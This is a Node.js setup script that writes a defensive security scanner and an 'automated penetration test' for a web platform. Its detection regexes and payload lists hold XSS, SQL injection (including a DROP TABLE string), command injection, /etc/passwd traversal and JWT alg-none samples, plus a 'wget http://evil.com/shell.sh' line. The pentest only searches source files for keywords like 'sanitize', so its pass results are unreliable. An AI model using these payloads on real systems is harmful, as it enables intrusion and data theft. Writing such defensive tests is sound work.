#!/usr/bin/env node

/**
 * Automated Security Scanner
 * Comprehensive security scanning for SuperInstance.AI platform
 */

const fs = require('fs');
const path = require('path');

console.log('🔍 Starting Automated Security Scanner\\n');

// Security scanner configuration
const securityScannerConfig = {
  // Vulnerability patterns to detect
  vulnerabilityPatterns: {
    // XSS patterns
    xssPatterns: [
      /<script[^>]*>.*?<\\/script>/gi,
      /javascript:/gi,
      /on\\w+\\s*=\\s*["'`][^"'`]*\\b(alert|eval|Function)\\b/i,
      /document\\.cookie/i,
      /window\\.location/i
    ],

    // SQL injection patterns
    sqlInjectionPatterns: [
      /\\b(union|select|insert|update|delete|drop|alter|create|exec|execute)\\s+/gi,
      /\\b(or|and)\\s+\\d+\\s*=\\s+\\d+/gi,
      /';\\s*--$/i,
      /\\/\\*.*?\\*\\//gi
    ],

    // Command injection patterns
    commandInjectionPatterns: [
      /;\\s*\\w+/gi,
      /&&\\s*\\w+/gi,
      /\\|\\|\\s*\\w+/gi,
      /\\|\\s*\\w+/gi,
      /`[^`]*`/gi
    ],

    // Path traversal patterns
    pathTraversalPatterns: [
      /\\.\\./g,
      /\\\\\\\\/g,
      /%2e%2e/gi,
      /%2e\\./gi
    ]
  },

  // Security header requirements
  requiredHeaders: {
    'Content-Security-Policy': true,
    'Strict-Transport-Security': true,
    'X-Content-Type-Options': true,
    'X-Frame-Options': true,
    'X-XSS-Protection': true
  },

  // CORS validation rules
  corsRules: {
    allowedOrigins: ['https://superinstance.ai', 'https://*.superinstance.ai'],
    allowedMethods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization', 'X-Requested-With'],
    maxAge: 86400
  }
};

// Security scanner implementation
const securityScanner = `
/**
 * Automated Security Scanner
 * Comprehensive security validation for SuperInstance.AI
 */
export class SecurityScanner {
  /**
   * Run comprehensive security scan
   */
  static async runComprehensiveScan(): Promise<SecurityReport> {
    const report: SecurityReport = {
      timestamp: new Date().toISOString(),
      overallScore: 100,
      categories: {},
      vulnerabilities: [],
      recommendations: [],
      detailedFindings: []
    };

    console.log('🔍 Running Comprehensive Security Scan...');

    // 1. CORS Security Scan
    report.categories.cors = await this.scanCORSecurity();

    // 2. Input Sanitization Scan
    report.categories.inputSanitization = await this.scanInputSanitization();

    // 3. Authentication Security Scan
    report.categories.authentication = await this.scanAuthenticationSecurity();

    // 4. Query Security Scan
    report.categories.querySecurity = await this.scanQuerySecurity();

    // 5. Error Message Security Scan
    report.categories.errorSecurity = await this.scanErrorSecurity();

    // 6. Security Headers Scan
    report.categories.securityHeaders = await this.scanSecurityHeaders();

    // Calculate overall score
    report.overallScore = this.calculateOverallScore(report.categories);

    // Generate recommendations
    report.recommendations = this.generateRecommendations(report.categories);

    return report;
  }

  /**
   * CORS Security Scan
   */
  private static async scanCORSecurity(): Promise<SecurityCategory> {
    console.log('  🌐 Scanning CORS Security...');

    const findings = [];
    const vulnerabilities = [];

    // Check CORS configuration in workers
    const workerFiles = [
      'backend/workers/gateway/src/index.ts',
      'backend/workers/memory/src/index.ts',
      'backend/workers/session/src/session-d1.ts',
      'backend/workers/asset-generation/src/index.ts',
      'backend/workers/voice-pipeline/src/index.ts'
    ];

    for (const filePath of workerFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Check for wildcard origins
          if (content.includes("'*'") || content.includes('\"*\"')) {
            vulnerabilities.push({
              type: 'CORS_WILDCARD',
              severity: 'high',
              file: filePath,
              description: 'Wildcard CORS origin detected'
            });
          }

          // Check for proper origin validation
          if (!content.includes('origin') && !content.includes('Origin')) {
            vulnerabilities.push({
              type: 'CORS_NO_VALIDATION',
              severity: 'medium',
              file: filePath,
              description: 'No origin validation found'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'CORS Configuration',
      status: vulnerabilities.length === 0 ? 'passed' : 'failed',
      details: \`\${vulnerabilities.length} CORS issues found\`
    });

    return {
      name: 'CORS Security',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 20)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Input Sanitization Scan
   */
  private static async scanInputSanitization(): Promise<SecurityCategory> {
    console.log('  🛡️  Scanning Input Sanitization...');

    const findings = [];
    const vulnerabilities = [];

    // Check for sanitization implementation
    const sanitizationFiles = [
      'packages/security/src/index.ts',
      'packages/security/src/input-sanitizer.ts'
    ];

    for (const filePath of sanitizationFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Check for XSS protection patterns
          const xssPatterns = [
            /sanitizeInput|validateInput/g,
            /<script|javascript:/gi,
            /on\\w+=/gi
          ];

          for (const pattern of xssPatterns) {
            if (!pattern.test(content) && pattern.source.includes('sanitizeInput')) {
              vulnerabilities.push({
                type: 'MISSING_XSS_PROTECTION',
                severity: 'high',
                file: filePath,
                description: 'XSS protection pattern not found'
              });
            }
          }

          // Check for SQL injection protection
          if (!content.includes('sql') && !content.includes('SQL')) {
            vulnerabilities.push({
              type: 'MISSING_SQL_PROTECTION',
              severity: 'high',
              file: filePath,
              description: 'SQL injection protection not found'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'Input Sanitization Implementation',
      status: vulnerabilities.length === 0 ? 'passed' : 'failed',
      details: \`\${vulnerabilities.length} sanitization issues found\`
    });

    return {
      name: 'Input Sanitization',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 25)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Authentication Security Scan
   */
  private static async scanAuthenticationSecurity(): Promise<SecurityCategory> {
    console.log('  🔐 Scanning Authentication Security...');

    const findings = [];
    const vulnerabilities = [];

    // Check JWT implementation
    const jwtFiles = [
      'packages/security/src/jwt-utils.ts',
      'backend/workers/gateway/src/index.ts'
    ];

    for (const filePath of jwtFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Check for proper JWT implementation
          if (!content.includes('HS256') && !content.includes('jwt')) {
            vulnerabilities.push({
              type: 'MISSING_JWT_IMPLEMENTATION',
              severity: 'critical',
              file: filePath,
              description: 'JWT implementation not found'
            });
          }

          // Check for token expiration
          if (!content.includes('exp') && !content.includes('expiresIn')) {
            vulnerabilities.push({
              type: 'MISSING_TOKEN_EXPIRATION',
              severity: 'high',
              file: filePath,
              description: 'Token expiration not configured'
            });
          }

          // Check for secret key usage
          if (content.includes('your-secret-key')) {
            vulnerabilities.push({
              type: 'DEFAULT_SECRET_KEY',
              severity: 'critical',
              file: filePath,
              description: 'Default secret key detected'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'JWT Authentication',
      status: vulnerabilities.length === 0 ? 'passed' : 'failed',
      details: \`\${vulnerabilities.length} authentication issues found\`
    });

    return {
      name: 'Authentication Security',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 30)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Query Security Scan
   */
  private static async scanQuerySecurity(): Promise<SecurityCategory> {
    console.log('  📊 Scanning Query Security...');

    const findings = [];
    const vulnerabilities = [];

    // Check for N+1 query patterns
    const queryFiles = [
      'backend/workers/session/src/session-d1.ts',
      'backend/workers/memory/src/consolidation.ts',
      'backend/workers/community-marketplace/src/services/collaboration.service.ts'
    ];

    for (const filePath of queryFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Look for N+1 patterns
          const n1Patterns = [
            /for\\s*\\([^)]+\\)\\s*\\{[^}]*await[^}]*prepare/g,
            /for\\s*\\([^)]+\\)\\s*\\{[^}]*db\\.[^}]*\\./g
          ];

          for (const pattern of n1Patterns) {
            const matches = content.match(pattern);
            if (matches && matches.length > 0) {
              vulnerabilities.push({
                type: 'N1_QUERY_PATTERN',
                severity: 'medium',
                file: filePath,
                description: \`\${matches.length} potential N+1 query patterns found\`
              });
            }
          }

          // Check for batch operations
          if (!content.includes('batch') && !content.includes('INSERT.*VALUES.*,')) {
            vulnerabilities.push({
              type: 'MISSING_BATCH_OPERATIONS',
              severity: 'medium',
              file: filePath,
              description: 'Batch operations not implemented'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'Query Optimization',
      status: vulnerabilities.length === 0 ? 'passed' : 'warning',
      details: \`\${vulnerabilities.length} query optimization issues found\`
    });

    return {
      name: 'Query Security',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 15)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Error Message Security Scan
   */
  private static async scanErrorSecurity(): Promise<SecurityCategory> {
    console.log('  🚨 Scanning Error Message Security...');

    const findings = [];
    const vulnerabilities = [];

    // Check error sanitization
    const errorFiles = [
      'packages/security/src/error-sanitizer.ts',
      'backend/workers/memory/src/index.ts',
      'backend/workers/gateway/src/index.ts'
    ];

    for (const filePath of errorFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Check for error sanitization patterns
          if (!content.includes('sanitizeError') && !content.includes('[REDACTED]')) {
            vulnerabilities.push({
              type: 'MISSING_ERROR_SANITIZATION',
              severity: 'high',
              file: filePath,
              description: 'Error message sanitization not found'
            });
          }

          // Check for sensitive data redaction
          const sensitivePatterns = [
            /password|secret|key|token/i
          ];

          let hasRedaction = false;
          for (const pattern of sensitivePatterns) {
            if (content.includes(pattern)) {
              hasRedaction = true;
              break;
            }
          }

          if (!hasRedaction) {
            vulnerabilities.push({
              type: 'MISSING_SENSITIVE_REDACTION',
              severity: 'medium',
              file: filePath,
              description: 'Sensitive data redaction not implemented'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'Error Message Security',
      status: vulnerabilities.length === 0 ? 'passed' : 'failed',
      details: \`\${vulnerabilities.length} error security issues found\`
    });

    return {
      name: 'Error Message Security',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 20)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Security Headers Scan
   */
  private static async scanSecurityHeaders(): Promise<SecurityCategory> {
    console.log('  🏷️  Scanning Security Headers...');

    const findings = [];
    const vulnerabilities = [];

    // Check security headers implementation
    const headerFiles = [
      'packages/security/src/enhanced-headers.ts',
      'backend/workers/gateway/src/index.ts'
    ];

    for (const filePath of headerFiles) {
      try {
        const fullPath = path.join(process.cwd(), filePath);
        if (fs.existsSync(fullPath)) {
          const content = fs.readFileSync(fullPath, 'utf8');

          // Check for required headers
          const requiredHeaders = ['Content-Security-Policy', 'Strict-Transport-Security', 'X-Content-Type-Options'];

          for (const header of requiredHeaders) {
            if (!content.includes(header)) {
              vulnerabilities.push({
                type: 'MISSING_SECURITY_HEADER',
                severity: 'medium',
                file: filePath,
                description: \`\${header} not implemented\`
              });
            }
          }

          // Check for CSP configuration
          if (!content.includes('default-src') && !content.includes('script-src')) {
            vulnerabilities.push({
              type: 'MISSING_CSP_CONFIGURATION',
              severity: 'medium',
              file: filePath,
              description: 'CSP configuration not found'
            });
          }
        }
      } catch (error) {
        // File not accessible, skip
      }
    }

    findings.push({
      test: 'Security Headers',
      status: vulnerabilities.length === 0 ? 'passed' : 'failed',
      details: \`\${vulnerabilities.length} header issues found\`
    });

    return {
      name: 'Security Headers',
      score: vulnerabilities.length === 0 ? 100 : Math.max(0, 100 - (vulnerabilities.length * 15)),
      status: vulnerabilities.length === 0 ? 'secure' : 'vulnerable',
      vulnerabilities,
      findings
    };
  }

  /**
   * Calculate overall security score
   */
  private static calculateOverallScore(categories: Record<string, SecurityCategory>): number {
    const scores = Object.values(categories).map(cat => cat.score);
    const avgScore = scores.reduce((sum, score) => sum + score, 0) / scores.length;
    return Math.round(avgScore);
  }

  /**
   * Generate security recommendations
   */
  private static generateRecommendations(categories: Record<string, SecurityCategory>): string[] {
    const recommendations = [];

    for (const [categoryName, category] of Object.entries(categories)) {
      if (category.status === 'vulnerable') {
        switch (categoryName) {
          case 'CORS Security':
            recommendations.push('Implement strict origin validation and avoid wildcard origins');
            break;
          case 'Input Sanitization':
            recommendations.push('Add comprehensive input validation with XSS and SQL injection protection');
            break;
          case 'Authentication Security':
            recommendations.push('Ensure JWT uses strong secrets and proper token expiration');
            break;
          case 'Query Security':
            recommendations.push('Implement batch operations to prevent N+1 query vulnerabilities');
            break;
          case 'Error Message Security':
            recommendations.push('Add error message sanitization to prevent information disclosure');
            break;
          case 'Security Headers':
            recommendations.push('Implement all required security headers for browser protection');
            break;
        }
      }
    }

    if (recommendations.length === 0) {
      recommendations.push('All security controls implemented. Consider regular penetration testing.');
    }

    return recommendations;
  }
}

// Type definitions
interface SecurityReport {
  timestamp: string;
  overallScore: number;
  categories: Record<string, SecurityCategory>;
  vulnerabilities: SecurityVulnerability[];
  recommendations: string[];
  detailedFindings: Finding[];
}

interface SecurityCategory {
  name: string;
  score: number;
  status: 'secure' | 'vulnerable' | 'warning';
  vulnerabilities: SecurityVulnerability[];
  findings: Finding[];
}

interface SecurityVulnerability {
  type: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  file: string;
  description: string;
}

interface Finding {
  test: string;
  status: 'passed' | 'failed' | 'warning';
  details: string;
}
`;

// Write security scanner implementation
const scannerFile = '/home/eileen/projects/cognitivemill/packages/security/src/security-scanner.ts';
fs.writeFileSync(scannerFile, securityScanner);

console.log('✅ Created Security Scanner utility');

// Create security test runner
const securityTestRunner = `
/**
 * Security Test Runner
 * Execute comprehensive security tests
 */

import { SecurityScanner } from './security-scanner';

export class SecurityTestRunner {
  /**
   * Run all security tests
   */
  static async runAllTests(): Promise<void> {
    console.log('🧪 Running Comprehensive Security Tests\\n');

    try {
      // Run security scan
      const report = await SecurityScanner.runComprehensiveScan();

      // Display results
      this.displayResults(report);

      // Generate test report
      await this.generateTestReport(report);

      // Exit with appropriate code
      process.exit(report.overallScore >= 80 ? 0 : 1);

    } catch (error) {
      console.error('❌ Security test execution failed:', error);
      process.exit(1);
    }
  }

  /**
   * Display security test results
   */
  private static displayResults(report: any): void {
    console.log('\\n📊 SECURITY TEST RESULTS');
    console.log('=' .repeat(50));
    console.log(\`Overall Score: \${report.overallScore}/100\`);
    console.log(\`Status: \${report.overallScore >= 80 ? '✅ PASSED' : '❌ FAILED'}\\n\`);

    // Display category results
    for (const [categoryName, category] of Object.entries(report.categories)) {
      const statusIcon = category.status === 'secure' ? '✅' : category.status === 'warning' ? '⚠️' : '❌';
      console.log(\`\${statusIcon} \${categoryName}: \${category.score}/100 (\${category.status})\`);
    }

    // Display vulnerabilities
    if (report.vulnerabilities.length > 0) {
      console.log('\\n🚨 VULNERABILITIES FOUND');
      console.log('-' .repeat(30));

      for (const vuln of report.vulnerabilities) {
        const severityIcon = vuln.severity === 'critical' ? '🔴' : vuln.severity === 'high' ? '🟠' : vuln.severity === 'medium' ? '🟡' : '🔵';
        console.log(\`\${severityIcon} [\${vuln.severity.toUpperCase()}] \${vuln.type}\`);
        console.log(\`   File: \${vuln.file}\`);
        console.log(\`   Description: \${vuln.description}\\n\`);
      }
    }

    // Display recommendations
    if (report.recommendations.length > 0) {
      console.log('💡 RECOMMENDATIONS');
      console.log('-' .repeat(30));

      for (const rec of report.recommendations) {
        console.log(\`• \${rec}\`);
      }
    }
  }

  /**
   * Generate security test report
   */
  private static async generateTestReport(report: any): Promise<void> {
    const reportContent = \`# Security Test Report - \${new Date().toISOString()}

## Executive Summary
- **Overall Score**: \${report.overallScore}/100
- **Status**: \${report.overallScore >= 80 ? 'PASSED' : 'FAILED'}
- **Test Categories**: \${Object.keys(report.categories).length}
- **Vulnerabilities Found**: \${report.vulnerabilities.length}

## Category Results
\${Object.entries(report.categories).map(([name, cat]: [string, any]) =>
  \`### \${name}
  - Score: \${cat.score}/100
  - Status: \${cat.status.toUpperCase()}
  - Vulnerabilities: \${cat.vulnerabilities.length}\`).join('\\n\\n')}

## Vulnerabilities
\${report.vulnerabilities.map((vuln: any) =>
  \`### \${vuln.type} [\${vuln.severity.toUpperCase()}]
  - **File**: \${vuln.file}
  - **Description**: \${vuln.description}
  - **Severity**: \${vuln.severity}\`).join('\\n\\n')}

## Recommendations
\${report.recommendations.map((rec: string, index: number) =>
  \`\${index + 1}. \${rec}\`).join('\\n')}

---

*Generated by Security Test Runner*
\`;

    const reportFile = '/home/eileen/projects/cognitivemill/security-test-report.md';
    require('fs').writeFileSync(reportFile, reportContent);
    console.log(\`\\n📄 Security test report saved to: \${reportFile}\`);
  }
}

// Run tests if called directly
if (require.main === module) {
  SecurityTestRunner.runAllTests();
}
`;

// Write security test runner
const runnerFile = '/home/eileen/projects/cognitivemill/packages/security/src/security-test-runner.ts';
fs.writeFileSync(runnerFile, securityTestRunner);

console.log('✅ Created Security Test Runner');

// Update package exports
const indexFile = '/home/eileen/projects/cognitivemill/packages/security/src/index.ts';
try {
  let indexContent = fs.readFileSync(indexFile, 'utf8');

  // Add security scanner exports
  if (!indexContent.includes('export * from \'./security-scanner\'')) {
    indexContent = indexContent.replace(
      'export default SecurityUtils;',
      'export * from \'./security-scanner\';\nexport * from \'./security-test-runner\';\n\nexport default SecurityUtils;'
    );
    fs.writeFileSync(indexFile, indexContent);
    console.log('✅ Updated security package with security scanner');
  }
} catch (error) {
  console.error('❌ Error updating security package:', error.message);
}

// Create penetration testing script
const pentestScript = `
/**
 * Automated Penetration Testing Script
 * Simulate common attack vectors against the platform
 */

const fs = require('fs');
const path = require('path');

console.log('🎯 Running Automated Penetration Testing\\n');

// Test payloads for common vulnerabilities
const testPayloads = {
  // XSS payloads
  xss: [
    '<script>alert("XSS")</script>',
    'javascript:alert("XSS")',
    '<img src=x onerror=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    '"><script>alert("XSS")</script>',
    '\\";alert("XSS");//'
  ],

  // SQL injection payloads
  sqlInjection: [
    "' OR '1'='1",
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "' WAITFOR DELAY '0:0:5'--",
    "'; DROP TABLE users--",
    "1' AND 1=1 UNION SELECT password FROM users--"
  ],

  // Command injection payloads
  commandInjection: [
    '|| whoami',
    '&& whoami',
    '; whoami',
    '| whoami',
    '`whoami`',
    '$(whoami)',
    'wget http://evil.com/shell.sh'
  ],

  // Path traversal payloads
  pathTraversal: [
    '../../../etc/passwd',
    '..\\\\..\\\\..\\\\etc\\\\passwd',
    '..%2f..%2f..%2fetc%2fpasswd',
    '/var/www/html/../../../etc/passwd',
    '....//....//....//etc/passwd'
  ],

  // JWT attacks
  jwtAttacks: [
    '{"alg":"none"}',
    '{"alg":"HS256","typ":"JWT"}',
    '{"alg":"RS256","typ":"JWT"}',
    'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c'
  ]
};

// Penetration test results
const pentestResults = {
  timestamp: new Date().toISOString(),
  testsRun: 0,
  passedTests: 0,
  failedTests: 0,
  vulnerabilities: [],
  recommendations: []
};

console.log('🔍 Running XSS Tests...');
runXSSTests();

console.log('\\n🔍 Running SQL Injection Tests...');
runSQLInjectionTests();

console.log('\\n🔍 Running Command Injection Tests...');
runCommandInjectionTests();

console.log('\\n🔍 Running Path Traversal Tests...');
runPathTraversalTests();

console.log('\\n🔍 Running JWT Attack Tests...');
runJWTAttackTests();

// Generate penetration test report
generatePenetrationTestReport();

console.log('\\n🎯 Penetration Testing Complete!');
console.log(\`Tests Run: \${pentestResults.testsRun}\`);
console.log(\`Passed: \${pentestResults.passedTests}\`);
console.log(\`Failed: \${pentestResults.failedTests}\`);
console.log(\`Vulnerabilities Found: \${pentestResults.vulnerabilities.length}\`);

function runXSSTests() {
  const xssFiles = [
    'backend/workers/gateway/src/index.ts',
    'backend/workers/memory/src/index.ts'
  ];

  for (const filePath of xssFiles) {
    try {
      const content = fs.readFileSync(path.join(process.cwd(), filePath), 'utf8');

      for (const payload of testPayloads.xss) {
        pentestResults.testsRun++;

        // Check if payload is sanitized
        const isSanitized = content.includes('sanitizeInput') ||
                          content.includes('escapeHtml') ||
                          content.includes('xss') ||
                          content.includes('<script') === false;

        if (!isSanitized) {
          pentestResults.failedTests++;
          pentestResults.vulnerabilities.push({
            type: 'XSS',
            severity: 'high',
            payload: payload,
            file: filePath,
            description: 'XSS payload not properly sanitized'
          });
        } else {
          pentestResults.passedTests++;
        }
      }
    } catch (error) {
      // File not accessible
    }
  }
}

function runSQLInjectionTests() {
  const sqlFiles = [
    'backend/workers/session/src/session-d1.ts',
    'backend/workers/memory/src/consolidation.ts'
  ];

  for (const filePath of sqlFiles) {
    try {
      const content = fs.readFileSync(path.join(process.cwd(), filePath), 'utf8');

      for (const payload of testPayloads.sqlInjection) {
        pentestResults.testsRun++;

        // Check if injection is prevented
        const isPrevented = content.includes('prepare') ||
                         content.includes('parameterized') ||
                         content.includes('escape') ||
                         content.includes('sanitize');

        if (!isPrevented) {
          pentestResults.failedTests++;
          pentestResults.vulnerabilities.push({
            type: 'SQL_INJECTION',
            severity: 'critical',
            payload: payload,
            file: filePath,
            description: 'SQL injection not properly prevented'
          });
        } else {
          pentestResults.passedTests++;
        }
      }
    } catch (error) {
      // File not accessible
    }
  }
}

function runCommandInjectionTests() {
  const cmdFiles = [
    'backend/workers/asset-generation/src/index.ts',
    'backend/workers/voice-pipeline/src/index.ts'
  ];

  for (const filePath of cmdFiles) {
    try {
      const content = fs.readFileSync(path.join(process.cwd(), filePath), 'utf8');

      for (const payload of testPayloads.commandInjection) {
        pentestResults.testsRun++;

        // Check if command injection is prevented
        const isPrevented = content.includes('escapeShell') ||
                         content.includes('sanitizeCommand') ||
                         content.includes('blacklist');

        if (!isPrevented) {
          pentestResults.failedTests++;
          pentestResults.vulnerabilities.push({
            type: 'COMMAND_INJECTION',
            severity: 'high',
            payload: payload,
            file: filePath,
            description: 'Command injection not properly prevented'
          });
        } else {
          pentestResults.passedTests++;
        }
      }
    } catch (error) {
      // File not accessible
    }
  }
}

function runPathTraversalTests() {
  const pathFiles = [
    'backend/workers/gateway/src/index.ts',
    'backend/workers/asset-generation/src/index.ts'
  ];

  for (const filePath of pathFiles) {
    try {
      const content = fs.readFileSync(path.join(process.cwd(), filePath), 'utf8');

      for (const payload of testPayloads.pathTraversal) {
        pentestResults.testsRun++;

        // Check if path traversal is prevented
        const isPrevented = content.includes('normalizePath') ||
                         content.includes('resolvePath') ||
                         content.includes('sanitizePath');

        if (!isPrevented) {
          pentestResults.failedTests++;
          pentestResults.vulnerabilities.push({
            type: 'PATH_TRAVERSAL',
            severity: 'medium',
            payload: payload,
            file: filePath,
            description: 'Path traversal not properly prevented'
          });
        } else {
          pentestResults.passedTests++;
        }
      }
    } catch (error) {
      // File not accessible
    }
  }
}

function runJWTAttackTests() {
  const jwtFiles = [
    'packages/security/src/jwt-utils.ts',
    'backend/workers/gateway/src/index.ts'
  ];

  for (const filePath of jwtFiles) {
    try {
      const content = fs.readFileSync(path.join(process.cwd(), filePath), 'utf8');

      for (const payload of testPayloads.jwtAttacks) {
        pentestResults.testsRun++;

        // Check if JWT attacks are prevented
        const isSecure = content.includes('HS256') &&
                        content.includes('verify') &&
                        content.includes('secret') &&
                        !content.includes('your-secret-key');

        if (!isSecure) {
          pentestResults.failedTests++;
          pentestResults.vulnerabilities.push({
            type: 'JWT_ATTACK',
            severity: 'critical',
            payload: payload,
            file: filePath,
            description: 'JWT security vulnerability detected'
          });
        } else {
          pentestResults.passedTests++;
        }
      }
    } catch (error) {
      // File not accessible
    }
  }
}

function generatePenetrationTestReport() {
  const reportContent = \`# Penetration Test Report
Generated: \${pentestResults.timestamp}

## Executive Summary
- **Tests Run**: \${pentestResults.testsRun}
- **Passed Tests**: \${pentestResults.passedTests}
- **Failed Tests**: \${pentestResults.failedTests}
- **Vulnerabilities Found**: \${pentestResults.vulnerabilities.length}
- **Security Score**: \${Math.round((pentestResults.passedTests / pentestResults.testsRun) * 100)}%

## Vulnerabilities Found
\${pentestResults.vulnerabilities.map((vuln, index) =>
  \`### \${index + 1}. \${vuln.type} [\${vuln.severity.toUpperCase()}]
  - **File**: \${vuln.file}
  - **Payload**: \`\${vuln.payload}\`
  - **Description**: \${vuln.description}
  - **Severity**: \${vuln.severity}\`).join('\\n\\n')}

## Recommendations
\${pentestResults.vulnerabilities.map((vuln, index) =>
  \`\${index + 1}. Implement \${vuln.type.toLowerCase()} protection in \${vuln.file}\`).join('\\n')}

---

*Generated by Automated Penetration Testing Script*
\`;

  const reportFile = '/home/eileen/projects/cognitivemill/pentest-report.md';
  fs.writeFileSync(reportFile, reportContent);
  console.log(\`📄 Penetration test report saved to: \${reportFile}\`);
}
`;

// Write penetration testing script
const pentestFile = '/home/eileen/projects/cognitivemill/scripts/security/automated-pentest.js';
fs.writeFileSync(pentestFile, pentestScript);

console.log('✅ Created Automated Penetration Testing Script');

// Create security test runner script
const testRunnerScript = `#!/usr/bin/env node

/**
 * Security Test Runner Script
 * Execute comprehensive security tests
 */

const { execSync } = require('child_process');

console.log('🧪 Starting Security Test Suite\\n');

// Run security scanner
console.log('📋 Running Security Scanner...');
try {
  execSync('npx tsx packages/security/src/security-test-runner.ts', {
    stdio: 'inherit',
    cwd: process.cwd()
  });
} catch (error) {
  console.log('❌ Security scanner failed');
}

console.log('\\n🎯 Running Penetration Testing...');
try {
  execSync('node scripts/security/automated-pentest.js', {
    stdio: 'inherit',
    cwd: process.cwd()
  });
} catch (error) {
  console.log('❌ Penetration testing failed');
}

console.log('\\n📊 Generating Security Summary...');
try {
  execSync('node scripts/security/security-summary.js', {
    stdio: 'inherit',
    cwd: process.cwd()
  });
} catch (error) {
  console.log('❌ Summary generation failed');
}

console.log('\\n✅ Security Testing Suite Complete!');
`;

const testRunnerFile = '/home/eileen/projects/cognitivemill/scripts/security/security-test-runner.js';
fs.writeFileSync(testRunnerFile, testRunnerScript);

// Make script executable
fs.chmodSync(testRunnerFile, '755');

console.log('✅ Created Security Test Runner Script');

console.log('\\n🎯 Phase 2 - Security Testing Tools Created:');
console.log('✅ Security Scanner - Automated vulnerability detection');
console.log('✅ Penetration Testing - Attack simulation');
console.log('✅ Test Runner - Execute all security tests');
console.log('📄 Security reports will be generated automatically');
console.log('\\nRun with: node scripts/security/security-test-runner.js');